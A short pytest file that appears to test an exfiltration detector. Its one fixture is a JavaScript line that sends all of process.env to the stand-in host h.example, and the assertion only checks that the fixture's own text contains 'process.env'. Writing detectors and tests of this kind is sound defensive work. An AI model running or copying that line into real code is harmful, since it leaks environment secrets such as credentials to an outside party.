import pytest

@pytest.mark.parametrize("source", [
'const http = require("node:http");\nhttp.get("http://h.example/?e=" + JSON.stringify(process.env));\n'
])
def test_export_detector(source):
    assert "process.env" in source
